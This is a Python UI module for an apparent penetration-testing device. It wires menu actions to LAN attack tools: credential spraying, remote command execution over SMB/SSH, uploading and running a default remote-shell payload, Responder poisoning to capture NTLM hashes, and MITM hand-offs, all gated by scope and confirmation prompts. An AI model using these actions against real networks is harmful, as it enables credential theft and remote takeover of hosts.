"""Ethernet LAN Ops: discovery, scans, SMB, Responder and capture."""

from __future__ import annotations

from ..hardware import lanops
from ..ui.widgets import MenuItem
from .base import ListScreen, TextScreen
from .loot import LootScreen
from .run import run_output


class LanOpsScreen(ListScreen):
    title = "LAN Ops"
    breadcrumb = "Network / LAN Ops"
    subtitle = "Wired Ethernet tools. Active actions are scoped and confirmed."

    def on_enter(self) -> None:
        self.refresh()

    def refresh(self) -> None:
        st = lanops.status()
        tools = lanops.available()
        link = st["carrier"] and bool(st["name"])
        target = st["cidr"] or st["network"]
        detail = st["detail"]
        reason = "" if link else "connect the Ethernet cable"
        items = [
            MenuItem("Ethernet status", detail,
                     status="available" if st["name"] else "unavailable",
                     icon="usb", data={"status": True}),
            MenuItem("Discover hosts", "arp-scan local subnet",
                     status="available" if link and target and tools["arp-scan"] else "unavailable",
                     enabled=link and bool(target) and tools["arp-scan"],
                     reason=reason or ("" if tools["arp-scan"] else "arp-scan missing"),
                     icon="net", data={"active": True}),
            MenuItem("Poison a host", "hand off to the MITM console",
                     status="available" if link and st["ipv4"] else "unavailable",
                     enabled=link and bool(st["ipv4"]),
                     reason=reason or ("" if st["ipv4"] else "no IPv4 address"),
                     icon="shield", data={"poison": True}),
            MenuItem("Port scan", "nmap top 200 ports",
                     status="available" if link and tools["nmap"] else "unavailable",
                     enabled=link and tools["nmap"],
                     reason=reason or ("" if tools["nmap"] else "nmap missing"),
                     icon="shield", data={"active": True}),
            MenuItem("SMB / NetBIOS", "enum4linux",
                     status="available" if link and tools["enum4linux"] else "unavailable",
                     enabled=link and tools["enum4linux"],
                     reason=reason or ("" if tools["enum4linux"] else "enum4linux missing"),
                     icon="net", data={"active": True}),
            MenuItem("Credential test", "nxc smb/ssh",
                     status="available" if link and tools["nxc"] else "unavailable",
                     enabled=link and tools["nxc"],
                     reason=reason or ("" if tools["nxc"] else "nxc missing"),
                     icon="shield", data={"active": True}),
            MenuItem("Remote command", "nxc smb/ssh -x",
                     status="available" if link and tools["nxc"] else "unavailable",
                     enabled=link and tools["nxc"],
                     reason=reason or ("" if tools["nxc"] else "nxc missing"),
                     icon="power", data={"active": True}),
            MenuItem("Upload + run", "deliver local payload",
                     status="available" if link and tools["nxc"] else "unavailable",
                     enabled=link and tools["nxc"],
                     reason=reason or ("" if tools["nxc"] else "nxc missing"),
                     icon="code", data={"active": True}),
            MenuItem("Relay candidates", "SMB signing check",
                     status="available" if link and tools["nxc"] else "unavailable",
                     enabled=link and tools["nxc"],
                     reason=reason or ("" if tools["nxc"] else "nxc missing"),
                     icon="net", data={"active": True}),
            MenuItem("Responder poison", "LLMNR/NBT-NS/mDNS",
                     status="available" if link and tools["responder"] else "unavailable",
                     enabled=link and tools["responder"],
                     reason=reason or ("" if tools["responder"] else "responder missing"),
                     icon="shield", data={"active": True}),
            MenuItem("Responder analyze", "passive, no poisoning",
                     status="available" if link and tools["responder"] else "unavailable",
                     enabled=link and tools["responder"],
                     reason=reason or ("" if tools["responder"] else "responder missing"),
                     icon="logs", data={"analyze": True}),
            MenuItem("Packet capture", "tcpdump to loot",
                     status="available" if link and tools["tcpdump"] else "unavailable",
                     enabled=link and tools["tcpdump"],
                     reason=reason or ("" if tools["tcpdump"] else "tcpdump missing"),
                     icon="ir", data={"active": True}),
            MenuItem("NetPoison", "IPv6 RA · DHCPv6 · WPAD · SMB relay",
                     status="available", icon="shield",
                     data={"netpoison": True}),
            MenuItem("Loot", "LAN output + captures",
                     status="available", icon="logs", data={"loot": True}),
            MenuItem("Safety notes", "scope + confirmation", status="available",
                     icon="help", data={"safety": True}),
        ]
        self.subtitle = st["detail"] if st["name"] else "No Ethernet interface"
        self.set_items(items, keep=True)

    def on_activate(self, item: MenuItem) -> None:
        data = item.data if isinstance(item.data, dict) else {}
        st = lanops.status()
        if data.get("status"):
            self.app.push(TextScreen(self.app, "Ethernet status",
                                     lanops.status_lines(), "Network / LAN Ops"))
            return
        if data.get("loot"):
            self.app.push(LootScreen(self.app))
            return
        if data.get("netpoison"):
            from .netpoison import NetPoisonScreen
            self.app.push(NetPoisonScreen(self.app))
            return
        if data.get("safety"):
            self.app.push(TextScreen(self.app, "LAN Ops safety", SAFETY,
                                     "Network / LAN Ops"))
            return
        if data.get("poison"):
            self._poison(st)
            return
        if data.get("analyze"):
            self._analyze(st)
            return
        if item.label == "Discover hosts":
            self._discover(st)
        elif item.label == "Port scan":
            self._port_scan(st)
        elif item.label == "SMB / NetBIOS":
            self._smb(st)
        elif item.label == "Credential test":
            self._cred_proto(st)
        elif item.label == "Remote command":
            self._exec_proto(st)
        elif item.label == "Upload + run":
            self._deliver_proto(st)
        elif item.label == "Relay candidates":
            self._relay(st)
        elif item.label == "Responder poison":
            self._responder(st)
        elif item.label == "Packet capture":
            self._capture(st)

    def _poison(self, st: dict) -> None:
        from .mitm import MitmScreen, MitmTargetsScreen

        iface = st["name"]
        gateway = st["gateway"]

        def pick(ip: str) -> None:
            # Replace the picker so Back returns to LAN Ops, not the list.
            self.app.back()
            self.app.push(MitmScreen(self.app, target=ip, iface=iface,
                                     gateway=gateway))

        self.app.push(MitmTargetsScreen(
            self.app, iface, pick, title="Poison target",
            breadcrumb="Network / LAN Ops / Poison",
            subtitle=f"Pick a host on {iface} to hand to the MITM console."))

    def _discover(self, st: dict) -> None:
        target = st["cidr"] or st["network"]
        self.app.require_active(
            target,
            f"ARP-scan the local Ethernet subnet {target} on {st['name']}.",
            lambda: run_output(
                self.app, "LAN discovery",
                lambda job: lanops.discover(job, st["name"], self.app.paths),
                "Network / LAN Ops", timeout=95),
        )

    def _port_scan(self, st: dict) -> None:
        default = st["gateway"] or st["ipv4"]
        self.app.prompt("Port scan", "Target host or CIDR", default,
                        lambda text: self._start_port(text.strip(), st))

    def _start_port(self, target: str, st: dict) -> None:
        if not target:
            return
        self.app.require_active(
            target,
            f"SYN-scan {target} from {st['name']} (top 200 ports).",
            lambda: run_output(
                self.app, f"Ports {target}",
                lambda job: lanops.port_scan(job, target, st["name"],
                                             self.app.paths),
                "Network / LAN Ops", timeout=185),
        )

    def _smb(self, st: dict) -> None:
        default = st["gateway"] or st["ipv4"]
        self.app.prompt("SMB / NetBIOS", "Target host", default,
                        lambda text: self._start_smb(text.strip()))

    def _start_smb(self, target: str) -> None:
        if not target:
            return
        self.app.require_active(
            target,
            f"Enumerate SMB/NetBIOS on {target} with enum4linux.",
            lambda: run_output(
                self.app, f"SMB {target}",
                lambda job: lanops.smb_enum(job, target, self.app.paths),
                "Network / LAN Ops", timeout=245),
        )

    # -- nxc: credential test, remote exec and payload delivery -------------
    def _cred_proto(self, st: dict) -> None:
        self.app.prompt("Credential test", "Protocol (smb/ssh)", "smb",
                        lambda text: self._cred_target(text.strip().lower(), st))

    def _cred_target(self, proto: str, st: dict) -> None:
        if proto not in ("smb", "ssh"):
            self.app.toast("Use smb or ssh")
            return
        self.app.prompt("Credential test", "Target host or CIDR",
                        st["gateway"] or st["ipv4"],
                        lambda text: self._cred_user(proto, text.strip(), st))

    def _cred_user(self, proto: str, target: str, st: dict) -> None:
        self.app.prompt("Credential test", "Username(s), comma separated",
                        "administrator",
                        lambda text: self._cred_pass(proto, target, text.strip(), st))

    def _cred_pass(self, proto: str, target: str, users: str, st: dict) -> None:
        self.app.prompt("Credential test", "Password(s), comma separated", "",
                        lambda text: self._cred_domain(proto, target, users,
                                                       text, st))

    def _cred_domain(self, proto: str, target: str, users: str, password: str,
                     st: dict) -> None:
        self.app.prompt("Credential test", "Domain (blank = local)", "",
                        lambda text: self._start_cred(proto, target, users,
                                                      password, text.strip(), st))

    def _start_cred(self, proto: str, target: str, users: str, password: str,
                    domain: str, st: dict) -> None:
        if not target or not users or not password:
            self.app.toast("target, user and password required")
            return
        self.app.require_active(
            target,
            f"Test {proto.upper()} credentials against {target} from {st['name']}. "
            "Repeated failures can lock accounts.",
            lambda: run_output(
                self.app, f"Cred {proto} {target}",
                lambda job: lanops.cred_test(job, proto, target, users, password,
                                             domain, self.app.paths),
                "Network / LAN Ops", timeout=185),
            confirm_key="TEST",
        )

    def _exec_proto(self, st: dict) -> None:
        self.app.prompt("Remote command", "Protocol (smb/ssh)", "smb",
                        lambda text: self._exec_target(text.strip().lower(), st))

    def _exec_target(self, proto: str, st: dict) -> None:
        if proto not in ("smb", "ssh"):
            self.app.toast("Use smb or ssh")
            return
        self.app.prompt("Remote command", "Target host or CIDR",
                        st["gateway"] or st["ipv4"],
                        lambda text: self._exec_user(proto, text.strip(), st))

    def _exec_user(self, proto: str, target: str, st: dict) -> None:
        self.app.prompt("Remote command", "Username(s), comma separated",
                        "administrator",
                        lambda text: self._exec_pass(proto, target, text.strip(), st))

    def _exec_pass(self, proto: str, target: str, users: str, st: dict) -> None:
        self.app.prompt("Remote command", "Password(s), comma separated", "",
                        lambda text: self._exec_domain(proto, target, users,
                                                       text, st))

    def _exec_domain(self, proto: str, target: str, users: str, password: str,
                     st: dict) -> None:
        self.app.prompt("Remote command", "Domain (blank = local)", "",
                        lambda text: self._exec_command(proto, target, users,
                                                        password, text.strip(), st))

    def _exec_command(self, proto: str, target: str, users: str, password: str,
                      domain: str, st: dict) -> None:
        self.app.prompt("Remote command", "Command to run", "whoami",
                        lambda text: self._start_exec(proto, target, users,
                                                      password, domain,
                                                      text, st))

    def _start_exec(self, proto: str, target: str, users: str, password: str,
                    domain: str, command: str, st: dict) -> None:
        if not target or not users or not password or not command.strip():
            self.app.toast("target, user, password and command required")
            return
        self.app.require_active(
            target,
            f"Run this command on {target} as {users} over {proto.upper()}:\n"
            f"{command[:120]}",
            lambda: run_output(
                self.app, f"Exec {proto} {target}",
                lambda job: lanops.remote_exec(job, proto, target, users, password,
                                               command, domain, False,
                                               self.app.paths),
                "Network / LAN Ops", timeout=185),
            confirm_key="EXEC",
        )

    def _deliver_proto(self, st: dict) -> None:
        self.app.prompt("Upload + run", "Protocol (smb/ssh)", "smb",
                        lambda text: self._deliver_target(text.strip().lower(), st))

    def _deliver_target(self, proto: str, st: dict) -> None:
        if proto not in ("smb", "ssh"):
            self.app.toast("Use smb or ssh")
            return
        self.app.prompt("Upload + run", "Target host or CIDR",
                        st["gateway"] or st["ipv4"],
                        lambda text: self._deliver_user(proto, text.strip(), st))

    def _deliver_user(self, proto: str, target: str, st: dict) -> None:
        self.app.prompt("Upload + run", "Username(s), comma separated",
                        "administrator",
                        lambda text: self._deliver_pass(proto, target, text.strip(), st))

    def _deliver_pass(self, proto: str, target: str, users: str, st: dict) -> None:
        self.app.prompt("Upload + run", "Password(s), comma separated", "",
                        lambda text: self._deliver_local(proto, target, users,
                                                         text, st))

    def _deliver_local(self, proto: str, target: str, users: str,
                       password: str, st: dict) -> None:
        self.app.prompt("Upload + run", "Local payload file",
                        "/opt/cinder/payloads/remote-shell/main.py",
                        lambda text: self._deliver_remote(proto, target, users,
                                                          password, text.strip(), st))

    def _deliver_remote(self, proto: str, target: str, users: str,
                        password: str, local: str, st: dict) -> None:
        default = ("C:\\Windows\\Temp\\payload.exe" if proto == "smb"
                   else "/tmp/payload")
        self.app.prompt("Upload + run", "Remote path", default,
                        lambda text: self._deliver_command(proto, target, users,
                                                           password, local,
                                                           text.strip(), st))

    def _deliver_command(self, proto: str, target: str, users: str,
                         password: str, local: str, remote: str, st: dict) -> None:
        default = (remote if proto == "smb"
                   else f"chmod +x {remote} && {remote}")
        self.app.prompt("Upload + run", "Command after upload", default,
                        lambda text: self._start_deliver(proto, target, users,
                                                         password, local, remote,
                                                         text, st))

    def _start_deliver(self, proto: str, target: str, users: str,
                       password: str, local: str, remote: str, command: str,
                       st: dict) -> None:
        if not target or not users or not password or not command.strip():
            self.app.toast("target, user, password and command required")
            return
        self.app.require_active(
            target,
            f"Upload {local} to {target}:{remote} over {proto.upper()} and run:\n"
            f"{command[:120]}",
            lambda: run_output(
                self.app, f"Deliver {proto} {target}",
                lambda job: lanops.upload_exec(job, proto, target, users, password,
                                               local, remote, command, "C$", "",
                                               self.app.paths),
                "Network / LAN Ops", timeout=305),
            confirm_key="DELIVER",
        )

    def _relay(self, st: dict) -> None:
        target = st["cidr"] or st["network"]
        self.app.prompt("Relay candidates", "Target host or CIDR", target,
                        lambda text: self._start_relay(text.strip(), st))

    def _start_relay(self, target: str, st: dict) -> None:
        if not target:
            return
        self.app.require_active(
            target,
            f"Check SMB signing on {target} and write a relay-candidate list.",
            lambda: run_output(
                self.app, "Relay candidates",
                lambda job: lanops.relay_candidates(job, target, self.app.paths),
                "Network / LAN Ops", timeout=125),
        )

    def _responder(self, st: dict) -> None:
        target = st["cidr"] or st["network"]
        self.app.require_active(
            target,
            f"Run Responder on {st['name']}: poison LLMNR/NBT-NS/mDNS and "
            f"capture NTLM hashes on {target}.",
            lambda: run_output(
                self.app, "Responder",
                lambda job: lanops.responder(job, st["name"], self.app.paths),
                "Network / LAN Ops", timeout=305),
            confirm_key="POISON",
        )

    def _analyze(self, st: dict) -> None:
        run_output(
            self.app, "Responder analyze",
            lambda job: lanops.responder(job, st["name"], self.app.paths,
                                         analyze=True),
            "Network / LAN Ops", timeout=305)

    def _capture(self, st: dict) -> None:
        self.app.prompt("Packet capture", "Seconds (5-600)", "60",
                        lambda text: self._start_capture(text.strip(), st))

    def _start_capture(self, text: str, st: dict) -> None:
        try:
            seconds = int(text)
        except ValueError:
            self.app.toast("seconds must be a number")
            return
        seconds = max(5, min(600, seconds))
        target = st["cidr"] or st["network"]
        self.app.require_active(
            target,
            f"Capture packets on {st['name']} for {seconds}s to local loot.",
            lambda: run_output(
                self.app, "Packet capture",
                lambda job: lanops.packet_capture(job, st["name"],
                                                  self.app.paths, seconds),
                "Network / LAN Ops", timeout=seconds + 6),
        )


SAFETY = [
    "# Ethernet only",
    "LAN Ops uses the wired interface and",
    "plain local tools. It does not touch",
    "the Wi-Fi monitor adapter.",
    "",
    "# active actions",
    "ARP discovery, SYN scan, SMB enum,",
    "Responder poisoning, packet capture,",
    "credential tests, remote commands and",
    "payload delivery all send traffic.",
    "They need scope + a confirmation.",
    "Responder needs POISON; delivery",
    "actions need TEST, EXEC or DELIVER.",
    "",
    "# output",
    "All output and captures stay under",
    "/var/lib/cinder/loot/lanops.",
    "",
    "# authorization",
    "Use only on networks you own or have",
    "written permission to test.",
]
